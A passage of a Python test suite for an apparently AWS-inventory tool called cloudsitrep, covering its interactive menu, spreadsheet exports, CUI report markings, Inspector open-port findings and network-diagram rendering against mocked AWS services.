    # custom: groups 1, no types, then b at regions -> types question, b -> groups, b -> main menu, q
    answers = iter(["4", "1", "n", "b", "b", "B", "q"])
    monkeypatch.setattr("builtins.input", lambda p="": prompts.append(p) or next(answers))
    assert main(["menu"]) == 0 and not calls
    assert sum(p.startswith("Choose numbers") for p in prompts) == 2    # groups, asked again after b
    assert sum(p.startswith("Pick individual") for p in prompts) == 2    # asked again after going back
    assert "b at any question goes back one step" in capsys.readouterr().out
    # back from regions, change the groups, and carry on to a scan; 'back' also works, and b at the
    # main menu itself is harmless
    answers = iter(["b", "4", "1", "n", "back", "b", "1,2", "n", "1", "", "", "", "n", "", "", ""])
    assert main(["menu"]) == 0
    assert calls[0][0][2] == ["core", "ssm"] and calls[0][0][1] == ["us"]


def test_menu_export_hides_empty_and_unscanned_sheets_until_m(monkeypatch, capsys, menu_env):
    from cloudsitrep import export as ex
    from cloudsitrep.cli import save_export_data
    res = _synthetic({"ec2_instances": [{"InstanceId": "i-1", "Name": "a", "State": "running"}],
                      "ebs_volumes": []})
    save_export_data(res, menu_env, "Prod", quiet=True)
    s3, ec2 = _sheet_no("s3_buckets"), _sheet_no("ec2_instances")
    # saved data; "s3" is hidden (not in the last scan): told so; m shows every sheet; pick S3 -> offered a
    # scan -> n -> the list again -> EC2, then back out and quit
    answers = iter(["6", "1", "s3", "m", s3, "n", ec2, "b", "b", "b", "q"])
    monkeypatch.setattr("builtins.input", lambda *_: next(answers))
    assert main(["menu"]) == 0
    out = capsys.readouterr().out
    first, shown_all = out.split("Every sheet is listed")
    assert "Nothing matches 's3'" in first and "type m to show every sheet" in first
    assert "EC2 Instances  (1 row)" in first and "EBS Volumes" not in first and "S3 Buckets" not in first.split("Nothing matches")[0]
    lines = [ln.strip() for ln in shown_all.splitlines()]
    assert any(ln.endswith("S3 Buckets  (not in last scan)") for ln in lines)
    assert any(ln.endswith("EBS Volumes  (0 rows)") for ln in lines)
    shown = [ln.split(". ", 1)[1] for ln in lines if ln[:1].isdigit() and ". " in ln[:6]]
    for k in ex.all_view_keys():
        assert any(t.startswith(ex.view_title(k)) for t in shown), k
    # yes at the question switches this export to a scan of just the picked sheets
    import cloudsitrep.cli as cli
    calls = []
    monkeypatch.setattr(cli, "do_scan", lambda *a, **k: calls.append((a, k)) or 0)
    answers = iter(["6", "1", "m", s3, "y", "1", "Prod", "n", "1", ""])
    assert main(["menu"]) == 0
    assert calls[0][0][2] == ["s3_buckets"] and callable(calls[0][1]["on_result"])


def _sheet_menu(monkeypatch, menu_env, sheets, answers):
    from cloudsitrep.cli import save_export_data
    save_export_data(_synthetic(sheets), menu_env, "Prod", quiet=True)
    it = iter(answers)
    monkeypatch.setattr("builtins.input", lambda *_: next(it))
    return main(["menu"])


def test_menu_export_sheet_search_single_and_several(monkeypatch, capsys, menu_env):
    data = {"ec2_instances": [{"InstanceId": "i-1", "State": "running"}], "ebs_volumes": [{"VolumeId": "v-1"}],
            "ec2_health": [{"InstanceId": "i-1", "Status": "ok"}], "s3_buckets": [{"Name": "b"}]}
    # one word with one hit is picked; "ec2" has several -> a short list; "ebs" + a number mix with commas
    assert _sheet_menu(monkeypatch, menu_env, data, ["6", "1", "ebs, s3 buckets", "", "n"]) == 1
    out = capsys.readouterr().out
    assert "'ebs' -> EBS Volumes" in out and "Exporting: EBS Volumes, S3 Buckets" in out
    assert _sheet_menu(monkeypatch, menu_env, data, ["6", "1", "ec2", "2", "", "n"]) == 1
    out = capsys.readouterr().out
    assert "'ec2' matches 2" in out and "Exporting: EC2 Health and Events" in out
    assert _sheet_menu(monkeypatch, menu_env, data, ["6", "1", "nope", "b", "b", "b", "q"]) == 0
    assert "Nothing matches 'nope'" in capsys.readouterr().out


def test_menu_export_typed_contains_undo_and_review_cancel(monkeypatch, capsys, menu_env):
    import glob
    rows = [{"InstanceId": f"i-{n}", "Name": n, "State": st, "Region": "us-east-1", "LaunchTime": "2024-05-01T00:00:00Z"}
            for n, st in (("web1", "running"), ("web2", "stopped"), ("db1", "running"))]
    # All; Name~web (2 rows); u undoes it (3); Name~db (1 row, so nothing more to narrow); Excel; n = cancel
    answers = ["6", "1", _sheet_no("ec2_instances"), "1", "Name~web", "u", "Name~db", "", "n"]
    assert _sheet_menu(monkeypatch, menu_env, {"ec2_instances": rows}, answers) == 1
    from cloudsitrep import export as ex
    out = capsys.readouterr().out
    assert "-> 2 of 3 rows" in out and "Undone: Name contains web" in out and "-> 1 of 3 rows" in out
    assert "Filters so far: Name contains db" not in out         # one row left: the loop ended
    assert "Cancelled - nothing was written." in out
    assert (ex.NO_COMMAND_LINE if os.name == "nt" else "ec2_instances.Name~db") in out    # ~ isn't shown on Windows
    assert not glob.glob(str(menu_env / "exports" / "*"))        # nothing written
    # the examples use this sheet's columns; the date example appears because LaunchTime holds dates
    assert "Name~web" in out and "LaunchTime>30d" in out and "LaunchTime<2025-01-01" in out


def test_menu_export_filter_screen_hides_unique_columns_and_dateless_examples(monkeypatch, capsys, menu_env):
    rows = [{"Name": f"n{i}", "Owner": "x" if i < 2 else "y", "Note": f"note {i}"} for i in range(4)]
    assert _sheet_menu(monkeypatch, menu_env, {"s3_buckets": rows},
                       ["6", "1", _sheet_no("s3_buckets"), "", "", "n"]) == 1
    out = capsys.readouterr().out
    assert "Owner" in out and "x (2)" in out
    assert not any(ln.strip()[:2] == "1." and "Name " in ln for ln in out.splitlines())   # every name differs
    assert "Note   " not in out.split("Narrow it down")[1].split("Pick a column")[0]
    assert "Name~web" in out and ">30d" not in out and "2025-01-01" not in out              # no date column


def test_menu_scan_summary_names_the_groups(monkeypatch, capsys, menu_env):
    import cloudsitrep.cli as cli
    monkeypatch.setattr(cli, "do_scan", lambda *a, **k: 0)
    answers = iter(["4", "1,3", "n", "1", "1", "", "", "n", "1", "", "n"])
    monkeypatch.setattr("builtins.input", lambda *_: next(answers))
    assert main(["menu"]) == 1
    out = capsys.readouterr().out
    assert "Scan:       Core infrastructure, Patch Manager" in out and _shown("-s", "core,patching") in out
    from cloudsitrep.menu import GROUP_INFO
    from cloudsitrep.registry import GROUPS
    assert set(GROUP_INFO) == set(GROUPS)


def test_menu_export_list_has_every_sheet_without_saved_data(monkeypatch, capsys, menu_env):
    from cloudsitrep import export as ex
    answers = iter(["6", "b", "q"])
    monkeypatch.setattr("builtins.input", lambda *_: next(answers))
    assert main(["menu"]) == 0
    out = capsys.readouterr().out
    shown = [ln.strip().split(". ", 1)[1] for ln in out.splitlines() if ln.strip()[:1].isdigit() and ". " in ln[:8]]   # 100+ sheets: three-digit numbers
    for k in ex.all_view_keys():
        assert ex.view_title(k) in shown, k
    for title in ("OS Summary", "Software Summary", "Fix Commands", "S3 Buckets", "EBS Volumes"):
        assert title in shown


def test_export_os_software_summary_and_fix_commands(tmp_path, capsys):
    import zipfile
    from cloudsitrep import export as ex
    from cloudsitrep.cli import save_export_data
    res = _synthetic({
        "ec2_instances": [{"InstanceId": "i-1", "Name": "a", "State": "running", "OS": "Ubuntu 22.04"},
                          {"InstanceId": "i-2", "Name": "b", "State": "stopped", "OS": "Ubuntu 22.04"}],
        "software_inventory": [{"InstanceId": "i-1", "Software": "nginx", "Version": "1.24", "Publisher": "F5"},
                               {"InstanceId": "i-2", "Software": "nginx", "Version": "1.24", "Publisher": "F5"}],
        "ebs_volumes": [{"VolumeId": "vol-1", "SizeGiB": 5, "VolumeType": "gp2", "State": "available",
                         "Encrypted": False}]})
    found, checks = _findings(res)
    res.extras["ops"] = (found, checks)
    views = ex.build_views(res, res.extras["ops"])
    assert views["os_summary"][0]["OS"] == "Ubuntu 22.04" and views["os_summary"][0]["Total"] == 2
    assert views["software_summary"][0]["Software"] == "nginx" and views["software_summary"][0]["Instances"] == 2
    assert any("modify-volume" in r["Command"] for r in views["fix_commands"])
    assert ex.scan_services(["os_summary"]) == ["ec2_instances"]
    assert ex.scan_services(["software_summary"]) == ["software_inventory"]
    assert ex.scan_services(["fix_commands"]) == ["all"]
    out = tmp_path / "out"
    save_export_data(res, out, "Prod", quiet=True)
    assert main(["export", "--list", "-o", str(out)]) == 0
    listed = capsys.readouterr().out
    assert "os_summary" in listed and "software_summary" in listed and "fix_commands" in listed
    assert main(["export", "-s", "OS Summary,software_summary,fix_commands", "-o", str(out), "-q"]) == 0
    path = Path(capsys.readouterr().out.strip().splitlines()[-1])
    wb = load_workbook(path)
    assert wb.sheetnames == ["OS Summary", "Software Summary", "Fix Commands"]
    assert [c.value for c in wb["Fix Commands"][wb["Fix Commands"].max_row]] != []
    with zipfile.ZipFile(path) as z:
        for name in z.namelist():
            data = z.read(name).lower()
            assert b"cloudsitrep" not in data and b"sitrep" not in data, name


def _eol_export(tmp_path, name, rows):
    from cloudsitrep import export as ex
    meta = {"account": "123456789012", "accounts": ["123456789012"], "account_name": name,
            "started": "2026-12-16T10:00:00+00:00"}
    snap = ex.Snapshot(None, meta, {"ec2_instances": rows})
    parts = ex.prepare(snap, ["ec2_instances"], [])
    ws = load_workbook(ex.write_xlsx(snap, parts, tmp_path / "e.xlsx"))["EC2 Instances"]
    cells = [[c.value for c in r] for r in ws.iter_rows()]
    hdr = next(i for i, r in enumerate(cells) if "InstanceId" in r)
    return cells, hdr, [dict(zip(cells[hdr], r)) for r in cells[hdr + 1:]], parts, snap


def test_export_header_and_os_end_of_life(tmp_path):
    from datetime import date
    from cloudsitrep import export as ex
    rows = [{"InstanceId": "i-1", "OS": "Windows Server 2012 R2", "OSSupport": "Past end of support (2023-10-10)",
             "State": "running"},
            {"InstanceId": "i-2", "OS": "Unknown", "OSSupport": "", "State": "running"}]
    cells, hdr, out, parts, snap = _eol_export(tmp_path, "Prod", rows)
    assert cells[0][0] == "Prod - EC2 Instances" and cells[1][0] == "Account: 123456789012"
    flat = " ".join(str(v) for r in cells for v in r if v)
    assert not any(t in flat for t in ("Filter:", "Rows:", "Scanned:", "OSSupport")) and "sitrep" not in flat.lower()
    assert cells[hdr] == ["InstanceId", "OS", "OSEndOfLife", "State"]
    assert out[0]["OSEndOfLife"].date() == date(2023, 10, 10) and out[1]["OSEndOfLife"] is None
    assert [f[0] for f in ex.filter_columns(snap.views["ec2_instances"])].count("OSEndOfLife") <= 1
    ex.write_csvs(snap, parts, tmp_path / "csv")
    assert (tmp_path / "csv" / "EC2 Instances.csv").read_text(encoding="utf-8").splitlines()[1] == \
        "i-1,Windows Server 2012 R2,2023-10-10,running"


def test_export_os_end_of_life_for_old_snapshot_without_it(tmp_path):
    from datetime import date
    rows = [{"InstanceId": "i-1", "Name": "a", "OS": "RHEL 7 (version unknown)", "State": "running"}]
    cells, hdr, out, *_ = _eol_export(tmp_path, "", rows)
    assert cells[hdr] == ["InstanceId", "Name", "OS", "OSEndOfLife", "State"]
    assert out[0]["OSEndOfLife"].date() == date(2024, 6, 30)


def test_export_title_without_friendly_name_is_just_the_sheet(tmp_path):
    cells, *_ = _eol_export(tmp_path, "", [{"InstanceId": "i-1", "OS": "Unknown"}])
    assert cells[0][0] == "EC2 Instances" and cells[1][0] == "Account: 123456789012"


def _classification_run(monkeypatch, menu_env, partition, answers, saved=None):
    """Menu run with the partition detection patched; returns (printed classification prompts, do_scan calls)."""
    import cloudsitrep.cli as cli
    import cloudsitrep.menu as menu
    calls, prompts = [], []
    monkeypatch.setattr(cli, "do_scan", lambda *a, **k: calls.append((a, k)) or 0)
    monkeypatch.setattr(menu, "_partition", lambda s: partition)
    if saved is not None:
        menu_env.mkdir(parents=True, exist_ok=True)
        (menu_env / ".cloudsitrep-menu.json").write_text(json.dumps(saved))
    it = iter(answers)
    monkeypatch.setattr("builtins.input", lambda p="": prompts.append(p) or next(it))
    return prompts, calls


def test_menu_classification_commercial_offers_internal_and_cui(monkeypatch, capsys, menu_env):
    prompts, calls = _classification_run(monkeypatch, menu_env, "aws", ["1", "1", "", "n", "1", "", ""])
    assert main(["menu"]) == 0
    out = capsys.readouterr().out
    assert "(commercial account)" in out and "1. FOR INTERNAL USE ONLY" in out and "2. CUI" in out
    assert "CONFIDENTIAL" not in out.split("Classification of this report")[1].split("Use FIPS")[0].replace(
        "Organization", "") and not any(p.startswith("Organization") for p in prompts)
    assert calls[0][1]["marking"] == "FOR INTERNAL USE ONLY"
    assert json.loads((menu_env / ".cloudsitrep-menu.json").read_text())["classification"] == "internal"


def test_menu_classification_govcloud_is_cui_without_a_choice(monkeypatch, capsys, menu_env):
    prompts, calls = _classification_run(monkeypatch, menu_env, "aws-us-gov",
                                         ["1", "1", "Prod", "n", "Acme Corp", "", ""])
    assert main(["menu"]) == 0
    out = capsys.readouterr().out
    assert "Classification of this report: CUI" in out and "IL5" in out
    assert "CONFIDENTIAL" not in out and "INTERNAL" not in out.split("Classification of this report")[1].split("Use FIPS")[0]
    assert not any(p.startswith("Choose 1-") for p in prompts[2:])
    assert any("'Controlled by' line" in p for p in prompts)
    assert calls[0][1]["marking"] == "CUI" and calls[0][1]["organization"] == "Acme Corp"


def test_govcloud_refuses_classification_levels(monkeypatch):
    from cloudsitrep.marking import MarkingNotAllowed, MarkingRequired, resolve
    monkeypatch.delenv("CLOUDSITREP_MARKING", raising=False)
    for bad in ("CONFIDENTIAL", "Acme Confidential", "SECRET", "TOP SECRET//SCI", "secret//noforn"):
        with pytest.raises(MarkingNotAllowed):
            resolve("aws-us-gov", bad)
    assert issubclass(MarkingNotAllowed, MarkingRequired)                 # the CLI reports it and exits 2
    monkeypatch.setenv("CLOUDSITREP_MARKING", "COMPANY CONFIDENTIAL")
    with pytest.raises(MarkingNotAllowed):
        resolve("aws-us-gov")
    monkeypatch.delenv("CLOUDSITREP_MARKING")
    assert resolve("aws-us-gov", "CUI//SP-PRVCY") == "CUI//SP-PRVCY" and resolve("aws-us-gov", "none") == ""
    assert resolve("aws", "COMPANY CONFIDENTIAL") == "COMPANY CONFIDENTIAL"   # commercial: operator's choice


def test_menu_classification_unknown_partition_offers_both(monkeypatch, capsys, menu_env):
    prompts, calls = _classification_run(monkeypatch, menu_env, None, ["1", "1", "", "n", "2", "", "", ""])
    assert main(["menu"]) == 0
    out = capsys.readouterr().out
    assert "every choice is offered" in out
    assert "1. FOR INTERNAL USE ONLY" in out and "2. CUI" in out and "CONFIDENTIAL" not in out
    assert calls[0][1]["marking"] == "CUI"


def test_menu_classification_default_is_saved_choice_and_old_cui_migrates(monkeypatch, capsys, menu_env):
    # an old settings file with cui=true defaults to CUI (Enter at the question), organization asked for the line
    prompts, calls = _classification_run(monkeypatch, menu_env, "aws", ["1", "1", "", "n", "", "Acme", "", ""],
                                         saved={"cui": True, "organization": "Acme"})
    assert main(["menu"]) == 0
    assert calls[0][1]["marking"] == "CUI" and calls[0][1]["organization"] == "Acme"
    assert any(p.startswith("Choose 1-2 [2]") for p in prompts)
    # a saved choice that GovCloud doesn't allow becomes CUI, with nothing to choose
    prompts, calls = _classification_run(monkeypatch, menu_env, "aws-us-gov", ["1", "1", "", "n", "", "", ""],
                                         saved={"classification": "internal"})
    assert main(["menu"]) == 0
    assert calls[0][1]["marking"] == "CUI" and not any(p.startswith("Choose 1-2") for p in prompts)


def test_menu_classification_back_and_repeat(monkeypatch, capsys, menu_env):
    # b at the classification question -> FIPS, b again -> the friendly name; then CUI, back from the organization
    # question -> the classification again (internal), no organization asked
    prompts, calls = _classification_run(monkeypatch, menu_env, "aws",
                                         ["1", "1", "Prod", "n", "b", "b", "Prod2", "n", "2", "b", "1", "", ""])
    assert main(["menu"]) == 0
    assert sum(p.startswith("Friendly") for p in prompts) == 2
    assert sum(p.startswith("Choose 1-2") for p in prompts) == 3
    assert calls[0][1]["marking"] == "FOR INTERNAL USE ONLY" and calls[0][1]["account_name"] == "Prod2"
    # repeat last scan (3) reuses the saved classification
    it = iter(["3", ""])
    monkeypatch.setattr("builtins.input", lambda p="": next(it))
    assert main(["menu"]) == 0
    assert calls[1][1]["marking"] == "FOR INTERNAL USE ONLY"
    assert "FOR INTERNAL USE ONLY" in capsys.readouterr().out


def test_menu_saved_classification_is_checked_against_the_partition(monkeypatch, capsys, menu_env):
    saved = {"classification": "internal", "organization": "", "name": "Prod", "services": ["core"],
             "regions": ["us"], "formats": ["xlsx"], "fips": True}
    # export scan: saved internal + GovCloud -> no "keep these?", the report becomes CUI
    prompts, calls = _classification_run(monkeypatch, menu_env, "aws-us-gov",
                                         ["6", _sheet_no("ec2_instances"), "1", "", "Acme", "n", ""], saved=saved)
    assert main(["menu"]) == 0
    out = capsys.readouterr().out
    assert not any("keep these?" in p for p in prompts)
    assert "Classification of this report: CUI" in out and "CONFIDENTIAL" not in out
    assert calls[0][1]["marking"] == "CUI"
    # the same saved choice on a commercial account is still offered "keep these?"
    saved["classification"] = "internal"
    prompts, calls = _classification_run(monkeypatch, menu_env, "aws",
                                         ["6", _sheet_no("ec2_instances"), "1", "", ""], saved=saved)
    assert main(["menu"]) == 0
    assert any("keep these?" in p for p in prompts) and calls[0][1]["marking"] == "FOR INTERNAL USE ONLY"
    # repeat last scan: saved internal, profile now resolves to GovCloud -> classification asked again
    prompts, calls = _classification_run(monkeypatch, menu_env, "aws-us-gov", ["3", "1", "", ""], saved=saved)
    assert main(["menu"]) == 0
    assert "Classification of this report: CUI" in capsys.readouterr().out and calls[0][1]["marking"] == "CUI"


# ---- Inspector network reachability (open ports) ----

def _reach_finding(iid, port, steps, severity="MEDIUM", proto="TCP", end=None):
    t = datetime(2026, 12, 14, tzinfo=timezone.utc)
    return {"findingArn": f"arn-{iid}-{port}", "awsAccountId": "123456789012", "type": "NETWORK_REACHABILITY",
            "title": f"Port {port} is reachable", "description": "d", "severity": severity, "status": "ACTIVE",
            "firstObservedAt": t, "lastObservedAt": t, "remediation": {},
            "resources": [{"type": "AWS_EC2_INSTANCE", "id": iid}],
            "networkReachabilityDetails": {"protocol": proto, "openPortRange": {"begin": port, "end": end or port},
                                           "networkPath": {"steps": steps}}}


@mock_aws
def test_inspector_reachability_rows_and_ops_check(monkeypatch):
    from cloudsitrep.opschecks import run_ops_checks
    monkeypatch.setitem(AWS_FAKES, "BatchGetAccountStatus", {"accounts": [{"accountId": "123456789012",
        "state": {"status": "ENABLED"}, "resourceState": {"ec2": {"status": "ENABLED"}}}]})
    igw = [{"componentId": "igw-1", "componentType": "AWS::EC2::InternetGateway"},
           {"componentId": "sg-1", "componentType": "AWS::EC2::SecurityGroup"}]
    vpn = [{"componentId": "vgw-1", "componentType": "AWS::EC2::VPNGateway"},
           {"componentId": "sg-2", "componentType": "AWS::EC2::SecurityGroup"}]
    monkeypatch.setitem(AWS_FAKES, "ListFindings", {"findings": [
        _reach_finding("i-1", 22, igw, "HIGH"), _reach_finding("i-2", 443, vpn),
        _reach_finding("i-3", 1024, igw, end=65535)]})
    res = run_scan(AwsContext(), select(["inspector_reachability"]), [REGION], quiet=True)
    assert not res.errors, res.errors
    rows = {r["InstanceId"]: r for r in res.rows["inspector_reachability"]}
    assert (rows["i-1"]["Ports"], rows["i-1"]["ReachableFrom"], rows["i-1"]["Protocol"]) == ("22", "Internet", "TCP")
    assert rows["i-1"]["Path"] == "InternetGateway igw-1 > SecurityGroup sg-1"
    assert rows["i-2"]["ReachableFrom"] == "VPN" and rows["i-3"]["Ports"] == "1024-65535"
    found, _ = run_ops_checks(res)
    by = {f.resource: f for f in found if f.check == "Instance ports reachable from the Internet (Inspector)"}
    assert by["i-1"].severity == "High" and "22" in by["i-1"].detail and "not the host firewall" in by["i-1"].detail
    assert by["i-3"].severity == "High"          # 1024-65535 covers 3306, 5432 ...
    assert "i-2" not in by                       # VPN only
    from cloudsitrep import export as ex
    assert "inspector_reachability" in ex.all_view_keys()


@mock_aws
def test_inspector_reachability_off_or_no_ec2_scanning(monkeypatch):
    monkeypatch.setitem(AWS_FAKES, "BatchGetAccountStatus", {"accounts": [{"accountId": "123456789012",
                                                                           "state": {"status": "DISABLED"}}]})
    res = run_scan(AwsContext(), select(["inspector_reachability"]), [REGION], quiet=True)
    assert res.rows["inspector_reachability"] == [] and [e["Code"] for e in res.errors] == ["InspectorOff"]
    monkeypatch.setitem(AWS_FAKES, "BatchGetAccountStatus", {"accounts": [{"accountId": "123456789012",
        "state": {"status": "ENABLED"}, "resourceState": {"ec2": {"status": "DISABLED"}}}]})
    res = run_scan(AwsContext(), select(["inspector_reachability"]), [REGION], quiet=True)
    assert res.rows["inspector_reachability"] == []
    assert [e["Code"] for e in res.errors] == ["InspectorEc2ScanningOff"]


# ---- network diagram ----------------------------------------------------------------------------

def _network_seed():
    ec2 = boto3.client("ec2", region_name=REGION)
    vpc = ec2.create_vpc(CidrBlock="10.20.0.0/16")["Vpc"]["VpcId"]
    ec2.create_tags(Resources=[vpc], Tags=[{"Key": "Name", "Value": "prod-<b>&"}])
    pub = ec2.create_subnet(VpcId=vpc, CidrBlock="10.20.1.0/24", AvailabilityZone=f"{REGION}a")["Subnet"]["SubnetId"]
    priv = ec2.create_subnet(VpcId=vpc, CidrBlock="10.20.2.0/24", AvailabilityZone=f"{REGION}a")["Subnet"]["SubnetId"]
    iso = ec2.create_subnet(VpcId=vpc, CidrBlock="10.20.3.0/24", AvailabilityZone=f"{REGION}b")["Subnet"]["SubnetId"]
    igw = ec2.create_internet_gateway()["InternetGateway"]["InternetGatewayId"]
    ec2.attach_internet_gateway(InternetGatewayId=igw, VpcId=vpc)
    eip = ec2.allocate_address(Domain="vpc")["AllocationId"]
    nat = ec2.create_nat_gateway(SubnetId=pub, AllocationId=eip)["NatGateway"]["NatGatewayId"]
    rt_pub = ec2.create_route_table(VpcId=vpc)["RouteTable"]["RouteTableId"]
    ec2.create_route(RouteTableId=rt_pub, DestinationCidrBlock="0.0.0.0/0", GatewayId=igw)
    ec2.associate_route_table(RouteTableId=rt_pub, SubnetId=pub)
    rt_priv = ec2.create_route_table(VpcId=vpc)["RouteTable"]["RouteTableId"]
    ec2.create_route(RouteTableId=rt_priv, DestinationCidrBlock="0.0.0.0/0", NatGatewayId=nat)
    ec2.associate_route_table(RouteTableId=rt_priv, SubnetId=priv)
    # the isolated subnet has no association: it uses the main table, which has only the local route
    other = ec2.create_vpc(CidrBlock="10.30.0.0/16")["Vpc"]["VpcId"]
    pcx = ec2.create_vpc_peering_connection(VpcId=vpc, PeerVpcId=other)["VpcPeeringConnection"]["VpcPeeringConnectionId"]
    ec2.accept_vpc_peering_connection(VpcPeeringConnectionId=pcx)
    ami = ec2.describe_images(Owners=["amazon"])["Images"][0]["ImageId"]
    ec2.run_instances(ImageId=ami, MinCount=1, MaxCount=1, InstanceType="t3.micro", SubnetId=priv,
                      TagSpecifications=[{"ResourceType": "instance", "Tags": [{"Key": "Name", "Value": "app1"}]}])
    return {"vpc": vpc, "pub": pub, "priv": priv, "iso": iso, "igw": igw, "nat": nat, "pcx": pcx, "other": other}


@mock_aws
def test_network_collectors_and_diagram(tmp_path):
    import xml.etree.ElementTree as ET
    from cloudsitrep.netdiagram import Box, Line, build, classify_subnets, to_svg
    ids = _network_seed()
    res = run_scan(AwsContext(), select(["vpcs", "subnets", "route_tables", "internet_gateways", "vpc_peering",
                                         "nat_gateways", "ec2_instances"]), [REGION], quiet=True)
    assert not [e for e in res.errors if e["Severity"] == "error"], res.errors
    R = res.rows
    assert any(r["InternetGatewayId"] == ids["igw"] and r["VpcId"] == ids["vpc"] for r in R["internet_gateways"])
    assert any(r["VpcPeeringConnectionId"] == ids["pcx"] and r["Status"] == "active" for r in R["vpc_peering"])
    rt = next(r for r in R["route_tables"] if ids["pub"] in r["_subnets"])
    assert "0.0.0.0/0 -> " + ids["igw"] in rt["Routes"]

    kinds = {k: v[0] for k, v in classify_subnets(R["subnets"], R["route_tables"]).items()}
    assert kinds[ids["pub"]] == "subnet_public" and kinds[ids["priv"]] == "subnet_private_nat"
    assert kinds[ids["iso"]] == "subnet_isolated"

    diagrams = build(res)
    assert len(diagrams) == 1 and diagrams[0].region == REGION and diagrams[0].account == res.account
    d = diagrams[0]
    boxes = [s for s in d.shapes if isinstance(s, Box)]
    assert {"vpc", "az", "subnet_public", "subnet_private_nat", "subnet_isolated", "igw", "nat", "instance"} \
        <= {b.kind for b in boxes}
    assert any(isinstance(s, Line) and s.kind == "peering" for s in d.shapes)
    assert all(0 <= b.x and b.x + b.w <= d.width and 0 <= b.y and b.y + b.h <= d.height for b in boxes)

    svg = to_svg(d)
    root = ET.fromstring(svg)                       # well-formed XML
    text = " ".join(root.itertext())
    for want in ("app1", ids["pub"], "10.20.1.0/24", "Public", "Isolated", ids["igw"], ids["pcx"], "prod-<b>&"):
        assert want in text, want
    assert "<b>" not in svg                         # escaped, never markup
    assert "cloudsitrep" not in svg.lower() and "sitrep" not in svg.lower()


def test_network_diagram_is_bounded_and_skips_empty_scans():
    from cloudsitrep.netdiagram import MAX_ITEMS, MAX_VPCS, Box, build, to_svg
    from cloudsitrep.runner import ScanResult
    empty = ScanResult(account="1", partition="aws", arn="", regions=[REGION], started=datetime.now(timezone.utc))
    assert build(empty) == []
    base = {"Account": "111111111111", "Region": REGION}
    rows = {"vpcs": [{**base, "VpcId": f"vpc-{n:04d}", "Name": "x" * 90} for n in range(MAX_VPCS + 5)],
            "subnets": [{**base, "SubnetId": "subnet-1", "VpcId": "vpc-0000", "CidrBlock": "10.0.0.0/24",
                         "AvailabilityZone": f"{REGION}a"}],
            "ec2_instances": [{**base, "InstanceId": f"i-{n:05d}", "SubnetId": "subnet-1", "State": "running"}
                              for n in range(MAX_ITEMS + 25)]}
    res = ScanResult(account="111111111111", partition="aws", arn="", regions=[REGION],
                     started=datetime.now(timezone.utc), rows=rows)
    (d,) = build(res)
    assert sum(b.kind == "vpc" for b in d.shapes if isinstance(b, Box)) == MAX_VPCS
    assert sum(b.kind == "instance" and b.dot != "" for b in d.shapes if isinstance(b, Box)) == MAX_ITEMS   # not the legend swatch
    assert any(isinstance(b, Box) and b.label == "+25 more (listed below)" for b in d.shapes)
    assert any("more VPC" in n for n in d.notes)
    assert "..." in to_svg(d)                       # the 90-character names were shortened


@mock_aws
def test_html_report_network_section(tmp_path):
    from cloudsitrep.output import write_all
    ids = _network_seed()
    res = run_scan(AwsContext(), select(["vpcs", "subnets", "route_tables", "internet_gateways", "ec2_instances"]),
                   [REGION], quiet=True)
    html_path = next(p for p in write_all(res, tmp_path, ["html"], "Net") if str(p).endswith(".html"))
    text = html_path.read_text(encoding="utf-8")
    assert 'id="network"' in text and ids["pub"] in text and "Network diagram" in text
    svg = text[text.index('<svg xmlns="http://www.w3.org/2000/svg"'):]
    svg = svg[:svg.index("</svg>") + 6]
    assert "cloudsitrep" not in svg.lower() and "sitrep" not in svg.lower()

    bare = run_scan(AwsContext(), select(["s3_buckets"]), [REGION], quiet=True)   # no VPC data collected
    (tmp_path / "bare").mkdir()
    bare_html = next(p for p in write_all(bare, tmp_path / "bare", ["html"], "Bare") if str(p).endswith(".html"))
    assert 'id="network"' not in bare_html.read_text(encoding="utf-8")


def _png_pixels(data):
    """(width, height, rows of RGB bytes) from our own PNG (8-bit RGB, filter 0)."""
    import struct
    import zlib
    assert data[:8] == b"\x89PNG\r\n\x1a\n"
    w, h = struct.unpack(">II", data[16:24])
    idat, pos = b"", 8
    while pos < len(data):
        n = struct.unpack(">I", data[pos:pos + 4])[0]
        if data[pos + 4:pos + 8] == b"IDAT":
            idat += data[pos + 8:pos + 8 + n]
        pos += 12 + n
    raw = zlib.decompress(idat)
    stride = 1 + w * 3
    assert len(raw) == h * stride
    return w, h, [raw[y * stride + 1:(y + 1) * stride] for y in range(h)]


@mock_aws
def test_network_diagram_png_xlsx_and_drawio(tmp_path):
    import re
    import xml.etree.ElementTree as ET
    import zipfile
    from cloudsitrep import drawio, rasterdiagram
    from cloudsitrep.netdiagram import PALETTE, Box, build
    from cloudsitrep.output import write_all
    ids = _network_seed()
    res = run_scan(AwsContext(), select(["vpcs", "subnets", "route_tables", "internet_gateways", "vpc_peering",
                                         "nat_gateways", "ec2_instances"]), [REGION], quiet=True)
    res.marking = "CUI"
    (d,) = build(res)

    assert all(chr(c) in rasterdiagram.FONT or chr(c) == " " for c in range(32, 127))
    png = rasterdiagram.to_png(d, 2, "CUI")
    w, h, rows = _png_pixels(png)
    lw, lh = rasterdiagram.canvas_size(d, "CUI")
    assert (w, h) == (d.width * 2, d.height * 2 + 2 * rasterdiagram.BANNER_H * 2) == (lw * 2, lh * 2)
    assert tuple(rows[3][6:9]) == (0x50, 0x2B, 0x85) and tuple(rows[h - 3][6:9]) == (0x50, 0x2B, 0x85)   # CUI banners
    pub = next(b for b in d.shapes if isinstance(b, Box) and b.kind == "subnet_public")
    px, py = int(pub.x * 2) + 6, int((pub.y + pub.h - 3) * 2) + rasterdiagram.BANNER_H * 2
    fill = PALETTE["subnet_public"][0].lstrip("#")
    assert rows[py][px * 3:px * 3 + 3].hex() == fill
    w1, h1, _ = _png_pixels(rasterdiagram.to_png(d, 1))
    assert (w1, h1) == (d.width, d.height)           # no marking: no banner strips

    out = write_all(res, tmp_path, ["xlsx", "html"], "Net")
    xlsx = next(p for p in out if p.suffix == ".xlsx" and "Scan Errors" not in p.name)
    drawio_path = next(p for p in out if p.suffix == ".drawio")
    assert drawio_path.name.endswith(" - Network Diagram.drawio")
    with zipfile.ZipFile(xlsx) as z:
        assert "xl/media/image1.png" in z.namelist()
        assert z.read("xl/media/image1.png")[:8] == b"\x89PNG\r\n\x1a\n"
        assert not [n for n in z.namelist() if b"sitrep" in z.read(n).lower()]
    import openpyxl
    wb = openpyxl.load_workbook(xlsx)
    assert "Network Diagram" in wb.sheetnames
    ws = wb["Network Diagram"]
    assert ws["A1"].value == "CUI" and ws["A2"].value == "Net - Network Diagram"
    assert f"123456789012 {REGION}" in [c.value for c in ws["A"]]
    wb2 = openpyxl.Workbook()
    from cloudsitrep.netsheet import write_network_sheet
